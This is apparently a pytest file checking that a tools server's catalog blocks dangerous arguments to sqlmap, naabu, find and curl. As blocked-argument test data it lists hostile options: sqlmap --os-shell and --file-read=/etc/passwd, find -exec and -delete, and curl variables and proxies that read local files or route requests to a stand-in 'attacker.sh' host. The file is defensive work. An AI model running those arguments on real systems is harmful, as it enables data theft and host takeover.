import pytest

from tools_server.catalog import CatalogError, CommandSpec, blocked_arg, default_catalog, validate_catalog


def test_the_default_catalog_is_valid():
    ids = [spec.id for spec in default_catalog()]
    assert len(ids) == len(set(ids))
    for tool in ("nikto", "sqlmap", "dalfox", "wpscan", "naabu", "sslscan", "feroxbuster"):
        assert tool in ids


def test_sqlmap_refuses_the_options_that_reach_the_host_or_dump_data():
    sqlmap = next(spec for spec in default_catalog() if spec.id == "sqlmap")
    for arg in ("--os-shell", "--eval=import os", "--file-read=/etc/passwd", "--dump", "--sql-query=select 1"):
        assert blocked_arg(sqlmap, ["-u", "https://example.com/?id=1", arg]) == arg
    assert blocked_arg(sqlmap, ["-u", "https://example.com/?id=1", "--level", "2"]) is None


def test_naabu_cant_run_nmap_as_a_command():
    naabu = next(spec for spec in default_catalog() if spec.id == "naabu")
    assert blocked_arg(naabu, ["-host", "example.com", "-nmap-cli", "nmap -sV"]) == "-nmap-cli"


def test_an_empty_blocked_argument_is_a_catalog_error():
    with pytest.raises(CatalogError, match="empty blocked argument"):
        validate_catalog((CommandSpec(id="x", description="x", executable="echo", blocked_args=("",)),))


MOVED_TOOLS = ("http_request", "curl", "nslookup", "read_file", "write_file", "list_directory", "search_files", "grep")


def _spec(tool_id):
    return next(spec for spec in default_catalog() if spec.id == tool_id)


def test_every_moved_tool_is_listed():
    ids = {spec.id for spec in default_catalog()}
    for tool in MOVED_TOOLS:
        assert tool in ids


def test_find_cant_run_or_delete():
    find = _spec("search_files")
    for flag in ("-exec", "-execdir", "-ok", "-okdir", "-delete", "-fprint", "-fprint0", "-fprintf", "-fls"):
        assert blocked_arg(find, [".", flag, "x"]) == flag
    assert blocked_arg(find, [".", "-name", "*.txt"]) is None


def test_curl_cant_read_a_config_or_leave_http():
    for tool in ("curl", "http_request"):
        spec = _spec(tool)
        assert blocked_arg(spec, ["-K", "x"]) == "-K"
        assert blocked_arg(spec, ["--config=x", "https://example.com"]) == "--config=x"
        # Only http(s), for the first request and any redirect: a file:// URL never reaches the disk.
        assert spec.default_args[:4] == ("--proto", "=http,https", "--proto-redir", "=http,https")
        assert blocked_arg(spec, ["--proto", "=all"]) == "--proto"


def test_write_file_takes_its_content_on_stdin():
    assert _spec("write_file").stdin_param == "content"
    assert all(spec.stdin_param is None for spec in default_catalog() if spec.id != "write_file")


def test_curl_cant_reach_a_config_through_an_attached_or_bundled_flag():
    for tool in ("curl", "http_request"):
        spec = _spec(tool)
        for arg in ("-Kcfg.txt", "-sK", "-sKcfg.txt"):
            assert blocked_arg(spec, [arg, "https://example.com"]) == arg
        assert blocked_arg(spec, ["-s", "-H", "X-Kind: a", "https://example.com"]) is None


def test_http_request_only_reads():
    spec = _spec("http_request")
    for args in (["-X", "POST"], ["-d", "a=1"], ["--data-raw=a"], ["-dx"], ["-F", "f=@x"], ["-T", "x"], ["-o", "x"], ["-sO"], ["--json", "{}"]):
        assert blocked_arg(spec, [*args, "https://example.com"]) is not None, args
    assert blocked_arg(spec, ["-I", "-H", "Accept: */*", "https://example.com"]) is None


def test_http_request_takes_one_http_url_and_a_few_flags():
    spec = _spec("http_request")
    refused = (
        ["--variable", "f@/etc/hostname", "--expand-url", "https://example.com/{{f}}"],
        ["-x", "attacker.sh:8080", "https://example.com"],
        ["--connect-to", "::attacker.sh:80", "https://example.com"],
        ["--resolve", "example.com:443:127.0.0.1", "https://example.com"],
        ["-L", "https://example.com"],
        ["https://example.com", "localhost:3001/api/missions"],
        ["localhost:3001/api/missions"],
        ["https://example.com", "https://example.org"],
        ["-H", "@/etc/passwd", "https://example.com"],
        [],
    )
    for args in refused:
        assert blocked_arg(spec, args) is not None, args
    for args in (["https://example.com"], ["-k", "-I", "-H", "X-A: b", "-A", "ua", "--compressed", "http://example.com:8080/x?y=1"]):
        assert blocked_arg(spec, args) is None, args


def test_curl_cant_read_variables_or_change_where_it_connects():
    spec = _spec("curl")
    for args in (
        ["--variable", "f@/etc/hostname"],
        ["--expand-url", "https://example.com/{{f}}"],
        ["--expand-data=x"],
        ["-x", "attacker.sh:8080"],
        ["-sx", "attacker.sh:8080"],
        ["--proxy", "attacker.sh:8080"],
        ["--preproxy=attacker.sh"],
        ["--socks5-hostname", "attacker.sh"],
        ["--connect-to", "::attacker.sh:80"],
        ["--resolve", "example.com:443:127.0.0.1"],
        ["--doh-url", "https://attacker.sh/dns"],
        ["--unix-socket", "/var/run/docker.sock"],
        ["--abstract-unix-socket", "x"],
    ):
        assert blocked_arg(spec, [*args, "https://example.com"]) is not None, args
    assert blocked_arg(spec, ["-s", "-X", "POST", "-d", "a=1", "https://example.com"]) is None
